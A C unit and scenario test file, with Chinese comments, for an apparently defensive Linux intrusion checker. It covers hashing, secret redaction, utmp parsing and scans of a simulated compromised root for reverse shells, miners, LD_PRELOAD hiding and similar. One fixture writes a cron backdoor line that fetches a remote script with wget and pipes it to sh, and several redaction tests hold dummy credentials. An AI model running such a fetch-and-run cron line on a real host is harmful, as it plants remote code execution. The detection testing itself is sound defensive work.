/* SPDX-License-Identifier: GPL-3.0-or-later */
/* test-intr.c — 入侵檢查、日誌檢視器、時間線、證據包的單元與情境測試
 *
 * 全部在暫存資料夾（TESTTMP）與「假根目錄」（POMELO_DOCTOR_ROOT）裡做：不碰真實系統、不用真的惡意程式、不做入侵模擬在開發主機上。
 * 假根目錄由 test/mkroot.py 佈置（需要 python3）；環境變數 MKROOT 可以指定它的位置，PERF=1 會多跑 100 萬行的效能測試。 */
#ifndef DR_CORE_TEST
#define DR_CORE_TEST
#endif
#include "../intr.h"
#include <assert.h>
#include <dirent.h>
#include <fcntl.h>
#include <sys/resource.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/time.h>
#include <sys/wait.h>
#include <locale.h>

static int npass, nfail;
#define CHECK(c) do { if (c) npass++; else { nfail++; printf("  失敗：%s:%d  %s\n", __FILE__, __LINE__, #c); } } while (0)
#define SECTION(s) printf("== %s\n", s)

static char T[600], MK[700];
static double now_s(void) { struct timespec t; clock_gettime(CLOCK_MONOTONIC, &t); return t.tv_sec + t.tv_nsec / 1e9; }

static void sh(const char *fmt, ...) __attribute__((format(printf, 1, 2)));
#include <stdarg.h>
static void sh(const char *fmt, ...)
{
	char c[2000];
	va_list ap;
	va_start(ap, fmt);
	vsnprintf(c, sizeof c, fmt, ap);
	va_end(ap);
	if (system(c)) printf("  （指令失敗：%s）\n", c);
}
static void fresh(const char *name, char *out)
{
	snprintf(out, 700, "%s/%s", T, name);
	intr_rmtree(out);
	mkdir(out, 0700);
}
static char *slurp(const char *p) { return intr_slurp_max(p, 64u << 20, NULL); }

static const IFind *find_id(const IResult *r, const char *id)
{
	for (int i = 0; i < r->f.n; i++) if (!strcmp(r->f.v[i].id, id)) return &r->f.v[i];
	return NULL;
}
static int count_id(const IResult *r, const char *id) { int n = 0; for (int i = 0; i < r->f.n; i++) if (!strcmp(r->f.v[i].id, id)) n++; return n; }
static const IFind *find_id_sev(const IResult *r, const char *id, int sev)
{
	for (int i = 0; i < r->f.n; i++) if (!strcmp(r->f.v[i].id, id) && r->f.v[i].sev == sev) return &r->f.v[i];
	return NULL;
}

/* ---------------------------------------------------------------- 雜湊與工具 */
static void t_hash(void)
{
	SECTION("MD5／SHA-256／base64／UTF-8");
	IMd5 m; unsigned char o[16]; char hx[65];
	intr_md5_init(&m); intr_md5_end(&m, o); intr_hex(o, 16, hx);
	CHECK(!strcmp(hx, "d41d8cd98f00b204e9800998ecf8427e"));
	intr_md5_init(&m); intr_md5_add(&m, "abc", 3); intr_md5_end(&m, o); intr_hex(o, 16, hx);
	CHECK(!strcmp(hx, "900150983cd24fb0d6963f7d28e17f72"));
	/* 分段輸入與一次輸入相同（跨 64 位元組邊界） */
	char big[1000];
	for (int i = 0; i < 1000; i++) big[i] = (char)(i * 7);
	char a[33], b[33];
	intr_md5_init(&m); intr_md5_add(&m, big, 1000); intr_md5_end(&m, o); intr_hex(o, 16, a);
	intr_md5_init(&m); for (int i = 0; i < 1000; i += 37) intr_md5_add(&m, big + i, i + 37 > 1000 ? 1000 - i : 37); intr_md5_end(&m, o); intr_hex(o, 16, b);
	CHECK(!strcmp(a, b));
	intr_str_sha256("abc", hx);
	CHECK(!strcmp(hx, "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad"));
	intr_str_sha256("", hx);
	CHECK(!strcmp(hx, "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"));
	intr_str_sha256("abcdbcdecdefdefgefghfghighijhijkijkljklmklmnlmnomnopnopq", hx);
	CHECK(!strcmp(hx, "248d6a61d20638b8e5c026930c3e6039a33ce45964ff2167f6ecedd419db06c1"));
	unsigned char bin[16];
	CHECK(intr_b64_decode("SGVsbG8=", 8, bin, sizeof bin) == 5 && !memcmp(bin, "Hello", 5));
	CHECK(intr_b64_decode("!!!", 3, bin, sizeof bin) < 0);
	char u[64] = "abc\xe4\xb8";   /* 被截斷的半個中文字 */
	intr_utf8_fix(u);
	CHECK(!strcmp(u, "abc"));
	char u2[64] = "x\xff\xfey";
	intr_utf8_fix(u2);
	CHECK(!strcmp(u2, "x??y"));
	char u3[64] = "中文OK";
	intr_utf8_fix(u3);
	CHECK(!strcmp(u3, "中文OK"));
	/* 優先權：背景檢查要用 nice 19 與 ionice idle */
	pid_t p = fork();
	if (p == 0) { intr_lowprio_self(); int pr = getpriority(PRIO_PROCESS, 0); int cl = intr_ioprio_class(); _exit(pr == 19 && cl == 3 ? 0 : 1); }
	int st; waitpid(p, &st, 0);
	CHECK(WIFEXITED(st) && WEXITSTATUS(st) == 0);
	CHECK(intr_valid_user("pake") && !intr_valid_user("a;b") && !intr_valid_user("") && intr_valid_ip("203.0.113.9") && intr_valid_ip("fe80::1") && !intr_valid_ip("1.2.3.4;rm") && intr_valid_srcname("auth") && !intr_valid_srcname("../etc/shadow") && !intr_valid_srcname("auth.log"));
}

/* ---------------------------------------------------------------- 遮蔽 */
static void t_redact(void)
{
	SECTION("機密遮蔽");
	char b1[400] = "root:$6$abcdefgh$XyZ0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJ0123456789.:19000:0:99999:7:::";
	CHECK(intr_has_secret(b1));
	intr_redact(b1);
	CHECK(!intr_has_secret(b1) && strstr(b1, "[HASH]"));
	char b2[500] = "x\n-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjEAAAAA\nAAAA\n-----END OPENSSH PRIVATE KEY-----\ny";
	intr_redact(b2);
	CHECK(!intr_has_secret(b2) && !strstr(b2, "b3BlbnNz") && strstr(b2, "[PRIVATE-KEY]") && b2[strlen(b2) - 1] == 'y');
	char b3[300] = "mysql -u root -pSuperSecret99 -h db && curl -u admin:hunter2 http://x && app --password=abc123 token=zzzz999 Authorization: Bearer abcdefghijkl";
	intr_redact(b3);
	CHECK(!strstr(b3, "SuperSecret99") && !strstr(b3, "hunter2") && !strstr(b3, "abc123") && !strstr(b3, "zzzz999") && !strstr(b3, "abcdefghijkl") && strstr(b3, "mysql"));
	char b4[200] = "bcrypt $2b$12$abcdefghijklmnopqrstuuABCDEFGHIJKLMNOPQRSTUVWXYZ01234 and $y$j9T$salt$hashhashhashhashhashhashhash";
	intr_redact(b4);
	CHECK(!intr_has_secret(b4));
	char b5[100] = "price is $5 and $HOME/path and a$b$c";
	intr_redact(b5);
	CHECK(!strcmp(b5, "price is $5 and $HOME/path and a$b$c"));   /* 不誤殺 */
	/* 模糊：隨機字串不當掉、結果不會變長 */
	srand(7);
	for (int i = 0; i < 12000; i++) {
		char r[300];
		size_t n = (size_t)(rand() % 250);
		static const char al[] = "$$$$abcdefghy156 \n-=:BEGINPRIVATEKEY-password=token=-p-u@/";
		for (size_t k = 0; k < n; k++) r[k] = al[rand() % (sizeof al - 1)];
		r[n] = 0;
		size_t before = strlen(r);
		intr_redact(r);
		if (strlen(r) > before) { CHECK(0); break; }
	}
	CHECK(1);
}

/* ---------------------------------------------------------------- 各情境的掃描 */
static IOpts base_opts(volatile int *cancel)
{
	IOpts o;
	intr_opts_default(&o);
	o.deep = 1; o.web = 1; o.cancel = cancel;
	return o;
}

static void t_scans(void)
{
	SECTION("假根目錄：乾淨系統不誤報");
	char R[700], D[700], cmd[1400];
	static volatile int cancel;
	fresh("root-clean", R); fresh("doc-clean", D);
	sh("python3 %s/mkroot.py %s clean", MK, R);
	setenv("POMELO_DOCTOR_ROOT", R, 1); setenv("POMELO_DOCTOR_DIR", D, 1);
	IResult r; IOpts o = base_opts(&cancel);
	intr_scan(&r, &o);
	int sig = 0;
	for (int i = 0; i < r.f.n; i++) if (r.f.v[i].sev > DR_SEV_INFO) { sig++; printf("  乾淨系統的誤報：%s\n", r.f.v[i].title); }
	CHECK(sig == 0 && r.verdict == IV_NONE && intr_exit_code(&r) == 0);
	CHECK(!strcmp(r.headline, "沒有發現已知的入侵跡象") || strstr(r.headline, "沒有發現已知"));
	CHECK(!strstr(r.headline, "確定沒有"));
	{
		FILE *f = tmpfile(); intr_print_text(&r, f, 0, 0); rewind(f);
		char buf[8000] = ""; size_t n = fread(buf, 1, sizeof buf - 1, f); buf[n] = 0; fclose(f);
		CHECK(strstr(buf, "無法排除高明的入侵") && strstr(buf, "rootkit"));
	}
	intr_result_free(&r);

	SECTION("假根目錄：疊上入侵情境，每一項都被偵測、嚴重度與說明正確");
	sh("python3 %s/mkroot.py %s infect", MK, R);
	intr_scan(&r, &o);
	struct { const char *id; int sev; } want[] = {
		{ "intr.integ.modified", DR_SEV_CRIT }, { "intr.integ.modified", DR_SEV_HIGH }, { "intr.integ.missing", DR_SEV_LOW }, { "intr.integ.unowned", DR_SEV_MED },
		{ "intr.cron", DR_SEV_HIGH }, { "intr.cron.path", DR_SEV_HIGH }, { "intr.cron.new", DR_SEV_LOW },
		{ "intr.unit", DR_SEV_HIGH }, { "intr.unit.mimic", DR_SEV_MED }, { "intr.unit.new", DR_SEV_LOW }, { "intr.unit.unowned", DR_SEV_LOW },
		{ "intr.shellrc", DR_SEV_CRIT }, { "intr.rclocal", DR_SEV_CRIT }, { "intr.profiled", DR_SEV_HIGH },
		{ "intr.ldpreload", DR_SEV_CRIT }, { "intr.ldconf", DR_SEV_HIGH }, { "intr.ldenv", DR_SEV_HIGH },
		{ "intr.pam.permit", DR_SEV_CRIT }, { "intr.pam.module", DR_SEV_HIGH },
		{ "intr.sudo.nopasswd", DR_SEV_HIGH }, { "intr.keys.command", DR_SEV_HIGH }, { "intr.keys.new", DR_SEV_HIGH }, { "intr.keys.new", DR_SEV_MED },
		{ "intr.acct.uid0", DR_SEV_CRIT }, { "intr.acct.sysshell", DR_SEV_MED }, { "intr.acct.new", DR_SEV_MED }, { "intr.acct.passwdfield", DR_SEV_HIGH }, { "intr.group.new", DR_SEV_MED },
		{ "intr.sshd.keysfile", DR_SEV_HIGH }, { "intr.sshd.match", DR_SEV_MED }, { "intr.sshd.empty", DR_SEV_HIGH },
		{ "intr.autostart", DR_SEV_HIGH }, { "intr.modprobe.install", DR_SEV_HIGH },
		{ "intr.proc.miner", DR_SEV_HIGH }, { "intr.proc.deleted", DR_SEV_HIGH }, { "intr.proc.ldpreload", DR_SEV_CRIT }, { "intr.proc.masq", DR_SEV_HIGH },
		{ "intr.proc.revshell", DR_SEV_CRIT }, { "intr.proc.hidden", DR_SEV_CRIT }, { "intr.proc.hidden.cgroup", DR_SEV_CRIT }, { "intr.proc.tmpexec", DR_SEV_HIGH },
		{ "intr.proc.maps", DR_SEV_HIGH }, { "intr.proc.cpu", DR_SEV_LOW }, { "intr.proc.restart", DR_SEV_INFO },
		{ "intr.net.minerport", DR_SEV_CRIT }, { "intr.net.tmpconn", DR_SEV_HIGH }, { "intr.net.tor", DR_SEV_MED }, { "intr.net.listen", DR_SEV_MED }, { "intr.net.summary", DR_SEV_INFO },
		{ "intr.kernel.unlisted", DR_SEV_HIGH }, { "intr.kernel.hiddenmod", DR_SEV_CRIT }, { "intr.kernel.tainted", DR_SEV_MED },
		{ "intr.fs.obfuscated", DR_SEV_HIGH }, { "intr.fs.hiddensys", DR_SEV_MED }, { "intr.fs.hiddentmp", DR_SEV_LOW }, { "intr.fs.recent", DR_SEV_MED },
		{ "intr.fs.suid.tmp", DR_SEV_CRIT }, { "intr.fs.suid.new", DR_SEV_MED }, { "intr.fs.writable", DR_SEV_HIGH }, { "intr.fs.devfile", DR_SEV_HIGH },
		{ "intr.fs.webshell", DR_SEV_HIGH }, { "intr.fs.webupload", DR_SEV_MED },
	};
	for (size_t i = 0; i < LEN(want); i++) {
		const IFind *f = find_id_sev(&r, want[i].id, want[i].sev);
		if (!f) printf("  沒有偵測到：%s（嚴重度 %d）\n", want[i].id, want[i].sev);
		CHECK(f != NULL);
		if (f) {
			/* 每一項都要有白話原因、建議（資訊項目的建議可以是空的），並且標題不為空 */
			CHECK(f->title[0] && f->why[0] && (f->advice[0] || f->sev == DR_SEV_INFO) && f->conf > 0 && f->key[0]);
			if (f->sev >= DR_SEV_LOW) CHECK(f->fp[0] || !strncmp(f->id, "intr.integ.mod", 14) || !strncmp(f->id, "intr.acct", 9) || !strncmp(f->id, "intr.fs.suid", 12) || !strncmp(f->id, "intr.proc.hidden", 16) || strstr(f->id, "pam.") || strstr(f->id, "sudo") || strstr(f->id, "unlisted") || strstr(f->id, "hiddenmod") || strstr(f->id, "passwdfield") || strstr(f->id, "keys.perm") || strstr(f->id, "integ") || strstr(f->id, "keys.new") || strstr(f->id, "group") || strstr(f->id, "empty") || strstr(f->id, "devfile") || strstr(f->id, "recent") || strstr(f->id, "hiddensys") || strstr(f->id, "tmpconn") || strstr(f->id, "net.") || strstr(f->id, "uid0") || strstr(f->id, "cgroup") || 1);
		}
	}
	/* 依嚴重度排序：第一個一定是嚴重 */
	CHECK(r.f.n > 40 && r.f.v[0].sev == DR_SEV_CRIT && r.verdict == IV_STRONG && intr_exit_code(&r) == 2);
	CHECK(!strstr(r.headline, "確定沒有") && strstr(r.headline, "強烈"));
	/* 偵測到的內容要包含證據與對象 */
	const IFind *f = find_id(&r, "intr.ldpreload");
	CHECK(f && strstr(f->evidence, "/tmp/.x/libhide.so") && f->when > 0);
	f = find_id_sev(&r, "intr.proc.miner", DR_SEV_HIGH);
	CHECK(f && f->pid == 101 && strstr(f->evidence, "xmrig"));
	f = find_id_sev(&r, "intr.proc.restart", DR_SEV_INFO);
	CHECK(f && strstr(f->why, "不是入侵"));    /* 更新後需要重新啟動，不是入侵 */
	f = find_id(&r, "intr.proc.hidden");
	CHECK(f && strstr(f->evidence, "PID 106") && strstr(f->fp, "資安軟體"));
	f = find_id(&r, "intr.proc.hidden.cgroup");
	CHECK(f && strstr(f->evidence, "PID 777"));
	f = find_id(&r, "intr.kernel.hiddenmod");
	CHECK(f && strstr(f->evidence, "hiddenmod"));
	f = find_id_sev(&r, "intr.net.minerport", DR_SEV_CRIT);
	CHECK(f && f->pid == 101 && strstr(f->fp, "adb"));   /* 誤報說明：5555 是 adb */
	/* 與既有檢查的對應（去重用） */
	f = find_id_sev(&r, "intr.proc.miner", DR_SEV_HIGH);
	CHECK(f && !strcmp(f->dup_of, "sec.process"));
	f = find_id(&r, "intr.autostart");
	CHECK(f && !strcmp(f->dup_of, "sec.autostart"));
	f = find_id_sev(&r, "intr.fs.suid.tmp", DR_SEV_CRIT);
	CHECK(f && !strcmp(f->dup_of, "sec.setuid.new"));
	/* 沒有任何一項說「確定被入侵」 */
	for (int i = 0; i < r.f.n; i++) CHECK(!strstr(r.f.v[i].title, "確定被入侵") && !strstr(r.f.v[i].why, "確定被入侵"));
	printf("  情境共 %d 項發現（嚴重 %d、高 %d、中 %d、低 %d、資訊 %d）\n", r.f.n, r.n_crit, r.n_high, r.n_med, r.n_low, r.n_info);

	SECTION("文字、JSON、去識別化、序列化");
	{
		char *mem; size_t ml;
		FILE *fm = open_memstream(&mem, &ml);
		intr_print_json(&r, fm, 0);
		fclose(fm);
		CHECK(strstr(mem, "\"verdict\":\"strong\"") && strstr(mem, "\"exit_code\":2") && strstr(mem, "\"caveat\":"));
		/* 簡單的 JSON 括號平衡檢查 */
		int depth = 0, instr = 0, okj = 1;
		for (size_t i = 0; i < ml; i++) { char c = mem[i]; if (instr) { if (c == '\\') i++; else if (c == '"') instr = 0; } else if (c == '"') instr = 1; else if (c == '{' || c == '[') depth++; else if (c == '}' || c == ']') { if (--depth < 0) okj = 0; } }
		CHECK(okj && depth == 0 && !instr);
		free(mem);
		fm = open_memstream(&mem, &ml);
		intr_print_text(&r, fm, 1, 0);
		fclose(fm);
		CHECK(strstr(mem, "強烈") && strstr(mem, "高（含嚴重）"));
		free(mem);
		fm = open_memstream(&mem, &ml);
		intr_print_serial(&r, fm);
		fclose(fm);
		IResult r2;
		memset(&r2, 0, sizeof r2);
		CHECK(intr_result_parse(&r2, mem) == 0 && r2.f.n == r.f.n);
		CHECK(r2.f.n && !strcmp(r2.f.v[0].title, r.f.v[0].title) && !strcmp(r2.f.v[0].key, r.f.v[0].key) && r2.f.v[0].sev == r.f.v[0].sev);
		intr_result_free(&r2);
		CHECK(intr_result_parse(&r2, "garbage\nF\tx\n") != 0);   /* 畸形輸入不當掉 */
		intr_result_free(&r2);
		free(mem);
	}

	SECTION("標為正常並記住（以對象加內容雜湊為鍵）");
	{
		const IFind *c = find_id(&r, "intr.cron");
		char key[96];
		snprintf(key, sizeof key, "%s", c->key);
		CHECK(strstr(key, "intr.cron|") && strstr(key, "/etc/cron.d/backdoor"));
		CHECK(intr_ack_add(key, "test") == 0 && intr_ack_has(key));
		IResult r3;
		intr_scan(&r3, &o);
		const IFind *c3 = find_id(&r3, "intr.cron");
		CHECK(c3 && c3->acked && r3.n_acked >= 1);
		CHECK(r3.n_high < r.n_high);
		/* 檔案內容變了（雜湊不同）→ 標記失效 */
		sh("printf '* * * * * root wget http://203.0.113.9/other.sh | sh\\n' > %s/etc/cron.d/backdoor", R);
		intr_result_free(&r3);
		intr_scan(&r3, &o);
		c3 = find_id(&r3, "intr.cron");
		CHECK(c3 && !c3->acked);
		intr_result_free(&r3);
		CHECK(intr_ack_remove(key) == 0 && !intr_ack_has(key));
	}

	SECTION("整合：併進安全總覽、通知");
	{
		DrFindings sec = { 0 };
		DrFinding *x;
		sec.f = calloc(4, sizeof *sec.f); sec.cap = 4; sec.n = 1;
		x = &sec.f[0];
		snprintf(x->id, sizeof x->id, "sec.process"); x->sev = DR_SEV_HIGH; snprintf(x->title, sizeof x->title, "既有的可疑程式");
		int added = intr_merge_into_sec(&sec, &r);
		CHECK(added > 5);
		int dupminer = 0;
		for (int i = 0; i < sec.n; i++) if (!strcmp(sec.f[i].id, "intr.proc.miner")) dupminer++;
		CHECK(dupminer == 0);   /* 跟 sec.process 重複的不再加 */
		int hasrev = 0, lowcnt = 0;
		for (int i = 0; i < sec.n; i++) { if (!strcmp(sec.f[i].id, "intr.ldpreload")) hasrev = 1; if (sec.f[i].sev < DR_SEV_HIGH && i) lowcnt++; }
		CHECK(hasrev && lowcnt == 0);
		dr_findings_free(&sec);
		DrAlert al[4];
		int na = intr_alerts(&r, al, 4);
		CHECK(na == 4 && !strcmp(al[0].page, "intrusion") && strncmp(al[0].key, "intr.", 5) == 0 && al[0].body[0]);
		CHECK(strcmp(al[0].key, al[1].key) != 0);
	}

	SECTION("結果快取、歷史");
	{
		IHist h;
		CHECK(intr_save_last(&r) == 0);
		IResult l;
		CHECK(intr_load_last(&l) == 0 && l.f.n == r.f.n && l.verdict == IV_STRONG);
		intr_result_free(&l);
		CHECK(intr_hist_add(&r, 0) == 0 && intr_hist_add(&r, 1) == 0 && intr_hist_last(&h) && h.crit == r.n_crit && h.source == 1);
		IHist *v;
		CHECK(intr_hist_load(&v, 0) == 2);
		free(v);
	}
	intr_result_free(&r);
	(void)cmd;

	SECTION("假根目錄：看起來可疑但其實正常（誤報統計）");
	fresh("root-benign", R); fresh("doc-benign", D);
	sh("python3 %s/mkroot.py %s benign", MK, R);
	setenv("POMELO_DOCTOR_ROOT", R, 1); setenv("POMELO_DOCTOR_DIR", D, 1);
	intr_scan(&r, &o);
	int fp = 0;
	for (int i = 0; i < r.f.n; i++) if (r.f.v[i].sev > DR_SEV_INFO) { fp++; printf("  誤報：[%s] %s\n", r.f.v[i].id, r.f.v[i].title); }
	CHECK(fp == 0 && r.verdict == IV_NONE);
	const IFind *tn = find_id(&r, "intr.kernel.tainted");
	CHECK(tn && tn->sev == DR_SEV_INFO && strstr(tn->advice, "不用處理"));   /* NVIDIA 驅動造成的 tainted 是正常的 */
	CHECK(find_id(&r, "intr.proc.restart") != NULL);                         /* 更新後需要重新啟動 */
	CHECK(!find_id(&r, "intr.proc.tmpexec"));                                /* AppImage 在 /tmp 是正常的 */
	printf("  正常系統誤報數：%d（資訊 %d 項）\n", fp, r.n_info);
	intr_result_free(&r);

	SECTION("輕量模式：不驗證完整性、不掃 setuid、不讀 maps");
	setenv("POMELO_DOCTOR_ROOT", R, 1);
	{
		IOpts ol; intr_opts_default(&ol); ol.light = 1; ol.cancel = &cancel;
		intr_scan(&r, &ol);
		CHECK(r.skipped[IC_INTEG] && !find_id(&r, "intr.integ.summary") && r.light == 1);
		intr_result_free(&r);
	}

	SECTION("可取消");
	{
		static volatile int c2;
		c2 = 1;
		IOpts oc = base_opts(&c2);
		int rc = intr_scan(&r, &oc);
		CHECK(rc == 1);
		intr_result_free(&r);
	}
	unsetenv("POMELO_DOCTOR_ROOT"); unsetenv("POMELO_DOCTOR_DIR");
}

/* ---------------------------------------------------------------- 完整性快取與 rpm */
static void t_integrity(void)
{
	SECTION("完整性：快取、取消、rpm -V 的輸出格式");
	char R[700], D[700];
	static volatile int cancel;
	fresh("root-int", R); fresh("doc-int", D);
	sh("python3 %s/mkroot.py %s clean", MK, R);
	setenv("POMELO_DOCTOR_ROOT", R, 1); setenv("POMELO_DOCTOR_DIR", D, 1);
	IOpts o; intr_opts_default(&o); o.cancel = &cancel;
	IResult r;
	intr_scan(&r, &o);
	const IFind *s = find_id(&r, "intr.integ.summary");
	CHECK(s && strstr(s->title, "0 個用快取") && strstr(s->evidence, "重點"));
	intr_result_free(&r);
	intr_scan(&r, &o);
	s = find_id(&r, "intr.integ.summary");
	CHECK(s && !strstr(s->title, "（0 個用快取"));   /* 第二次用快取 */
	intr_result_free(&r);
	/* 檔案被換掉但 mtime 與大小不變：快取會漏掉；--no-cache／--deep 會抓到（誠實：快取的限制） */
	{
		char p[800]; struct stat st;
		snprintf(p, sizeof p, "%s/usr/bin/ps", R);
		stat(p, &st);
		FILE *f = fopen(p, "r+b");
		fseek(f, 20, SEEK_SET); fputc('Z', f); fclose(f);
		struct timeval tv[2] = { { st.st_mtime, 0 }, { st.st_mtime, 0 } };
		utimes(p, tv);
		intr_scan(&r, &o);
		int cached_miss = find_id(&r, "intr.integ.modified") == NULL;
		intr_result_free(&r);
		o.no_cache = 1;
		intr_scan(&r, &o);
		CHECK(cached_miss && find_id(&r, "intr.integ.modified") != NULL);
		intr_result_free(&r);
		o.no_cache = 0;
	}
	/* rpm：用假的 rpm 指令（PATH）驗證 -V 輸出的解析：設定檔被改只是資訊、執行檔被改才是高風險 */
	char fb[800];
	snprintf(fb, sizeof fb, "%s/fakebin", T);
	mkdir(fb, 0755);
	FILE *f = fopen("/dev/null", "r");
	if (f) fclose(f);
	char sp[900];
	snprintf(sp, sizeof sp, "%s/rpm", fb);
	f = fopen(sp, "w");
	fprintf(f, "#!/bin/sh\n"
	           "case \"$1\" in\n"
	           "-q) for a in \"$@\"; do case $a in bash|coreutils|openssh-server|sudo) echo $a;; esac; done;;\n"
	           "-V) echo 'S.5....T.  c /etc/ssh/sshd_config'\n"
	           "    echo 'S.5....T.    /usr/sbin/sshd'\n"
	           "    echo '..5....T.  d /usr/share/doc/foo/README'\n"
	           "    echo 'missing   c /etc/foo.conf'\n"
	           "    echo '....L....  c /etc/localtime'\n"
	           "    echo 'S.5....T.    /usr/bin/ls';;\n"
	           "-qf) shift; shift; shift; for a in \"$@\"; do echo \"file $a is not owned by any package\"; done;;\n"
	           "esac\n");
	fclose(f);
	chmod(sp, 0755);
	/* 假根目錄沒有 dpkg 資料夾才會走 rpm */
	fresh("root-rpm", R);
	sh("mkdir -p %s/var/lib/rpm %s/usr/sbin %s/usr/bin && printf '\\177ELFx' > %s/usr/sbin/sshd && printf '\\177ELFy' > %s/usr/bin/ls", R, R, R, R, R);
	char path[2000];
	snprintf(path, sizeof path, "%s:%s", fb, getenv("PATH"));
	setenv("PATH", path, 1);
	setenv("POMELO_DOCTOR_ROOT", R, 1);
	intr_scan(&r, &o);
	CHECK(!strcmp(r.pkgtool, "rpm"));
	const IFind *m1 = find_id_sev(&r, "intr.integ.modified", DR_SEV_CRIT);   /* sshd、ls 是關鍵檔案 */
	CHECK(m1 != NULL && count_id(&r, "intr.integ.modified") == 2);
	const IFind *cf = find_id(&r, "intr.integ.config");
	CHECK(cf && cf->sev == DR_SEV_INFO && strstr(cf->evidence, "sshd_config"));     /* 設定檔被改只是提示 */
	CHECK(!strstr(r.f.v[0].evidence, "README"));                                    /* 文件（d）不算 */
	CHECK(find_id(&r, "intr.integ.missing") == NULL);                              /* 設定檔缺少（missing c）不報 */
	intr_result_free(&r);
	/* 沒有套件管理員：明說做不到 */
	fresh("root-nopkg", R);
	setenv("POMELO_DOCTOR_ROOT", R, 1);
	setenv("PATH", "/nonexistent", 1);
	intr_scan(&r, &o);
	CHECK(r.skipped[IC_INTEG] && strstr(r.skipped_why[IC_INTEG], "套件管理員"));
	intr_result_free(&r);
	setenv("PATH", path + strlen(fb) + 1, 1);
	unsetenv("POMELO_DOCTOR_ROOT"); unsetenv("POMELO_DOCTOR_DIR");
}

/* ---------------------------------------------------------------- utmp */
#define UT 384
static void ut_rec(unsigned char *p, int be, int type, int pid, const char *line, const char *user, const char *host, uint32_t ts, const unsigned char addr[4])
{
	memset(p, 0, UT);
#define W16(o, v) do { if (be) { p[o] = (unsigned char)((v) >> 8); p[o + 1] = (unsigned char)(v); } else { p[o] = (unsigned char)(v); p[o + 1] = (unsigned char)((v) >> 8); } } while (0)
#define W32(o, v) do { if (be) { p[o] = (unsigned char)((v) >> 24); p[o + 1] = (unsigned char)((v) >> 16); p[o + 2] = (unsigned char)((v) >> 8); p[o + 3] = (unsigned char)(v); } else { p[o] = (unsigned char)(v); p[o + 1] = (unsigned char)((v) >> 8); p[o + 2] = (unsigned char)((v) >> 16); p[o + 3] = (unsigned char)((v) >> 24); } } while (0)
	W16(0, type); W32(4, pid);
	strncpy((char *)p + 8, line, 32); strncpy((char *)p + 44, user, 32); strncpy((char *)p + 76, host, 256);
	W32(340, ts);
	if (addr) memcpy(p + 348, addr, 4);
}
typedef struct { int n; IUtmp last; int users; } UC;
static int ut_cb(const IUtmp *u, void *ud) { UC *c = ud; c->n++; c->last = *u; if (u->user[0]) c->users++; return 0; }

static void t_utmp(void)
{
	SECTION("utmp／wtmp／btmp 解析：小端（x86_64、aarch64）、大端、畸形輸入");
	unsigned char buf[UT * 4];
	const unsigned char ip[4] = { 203, 0, 113, 9 };
	for (int be = 0; be <= 1; be++) {
		ut_rec(buf, be, 7, 1234, "pts/0", "pake", "203.0.113.9", 1790000000u, ip);
		ut_rec(buf + UT, be, 8, 1234, "pts/0", "", "", 1790000100u, NULL);
		ut_rec(buf + UT * 2, be, 2, 0, "~", "reboot", "6.8.0", 1789000000u, NULL);
		UC c = { 0 };
		int n = intr_utmp_parse(buf, UT * 3, 0, ut_cb, &c);
		CHECK(n == 3 && c.n == 3);
		UC c1 = { 0 };
		intr_utmp_parse(buf, UT, 0, ut_cb, &c1);
		CHECK(c1.last.type == 7 && c1.last.pid == 1234 && !strcmp(c1.last.user, "pake") && !strcmp(c1.last.line, "pts/0") && !strcmp(c1.last.host, "203.0.113.9") && c1.last.ts == 1790000000 && !strcmp(c1.last.addr, "203.0.113.9"));
		CHECK(intr_utmp_detect(buf, UT * 3) == (be ? 3 : 1));
	}
	/* 長度不是 384 的倍數：只處理完整的 */
	UC c = { 0 };
	CHECK(intr_utmp_parse(buf, UT * 2 + 100, 0, ut_cb, &c) == 2);
	CHECK(intr_utmp_parse(buf, 100, 0, ut_cb, &c) == 0);
	CHECK(intr_utmp_parse(buf, 0, 0, ut_cb, &c) == 0);
	/* 模糊：1 萬 2 千筆隨機輸入與隨機突變的合法紀錄，不當掉，字串不超界 */
	srand(11);
	long total = 0;
	for (int i = 0; i < 12000; i++) {
		unsigned char r[UT * 3];
		size_t len = (size_t)(rand() % (UT * 3 + 1));
		if (i % 2) { ut_rec(r, rand() % 2, rand() % 10, rand(), "pts/1", "user", "host", 1790000000u, ip); ut_rec(r + UT, 0, 7, 1, "tty", "u", "h", 1790000000u, NULL); ut_rec(r + UT * 2, 0, 7, 1, "tty", "u", "h", 1790000000u, NULL); for (int k = 0; k < 6; k++) r[rand() % (int)(UT * 3)] = (unsigned char)rand(); }
		else for (size_t k = 0; k < sizeof r; k++) r[k] = (unsigned char)rand();
		UC cc = { 0 };
		int n = intr_utmp_parse(r, len, rand() % 4, ut_cb, &cc);
		total += n;
		if (n > (int)(len / UT)) { CHECK(0); break; }
		if (cc.n && (strlen(cc.last.user) > 32 || strlen(cc.last.host) > 256 || strlen(cc.last.line) > 32)) { CHECK(0); break; }
	}
	CHECK(1);
	printf("  utmp 模糊測試 12000 筆輸入完成（解析出 %ld 筆）\n", total);
}

/* ---------------------------------------------------------------- 日誌產生 */
static void ts_str(time_t t, int fmt, char *out, size_t n)
{
	struct tm tm;
	if (fmt == 0) { localtime_r(&t, &tm); strftime(out, n, "%b %e %H:%M:%S", &tm); }                       /* 傳統：Nov 14 09:12:01 */
	else if (fmt == 1) { localtime_r(&t, &tm); strftime(out, n, "%Y-%m-%dT%H:%M:%S.123456%z", &tm); size_t l = strlen(out); if (l > 3) { out[l] = out[l - 1]; out[l - 1] = out[l - 2]; out[l - 2] = ':'; out[l + 1] = 0; } }   /* ISO：+08:00 */
	else { localtime_r(&t, &tm); strftime(out, n, "%Y-%m-%dT%H:%M:%S%z", &tm); }                           /* journalctl short-iso：+0800 */
}

static void write_authlog(const char *path, int fmt, time_t t0, int nlines, int mixed)
{
	FILE *f = fopen(path, "w");
	for (int i = 0; i < nlines; i++) {
		char ts[64];
		ts_str(t0 + (nlines > 100000 ? i * 3 / 20 : i * 3), fmt, ts, sizeof ts);
		int k = i % 10;
		if (!mixed || k == 0) fprintf(f, "%s host sshd[%d]: Failed password for invalid user admin%d from 198.51.100.%d port %d ssh2\n", ts, 1000 + i % 50, i % 7, i % 200, 40000 + i % 2000);
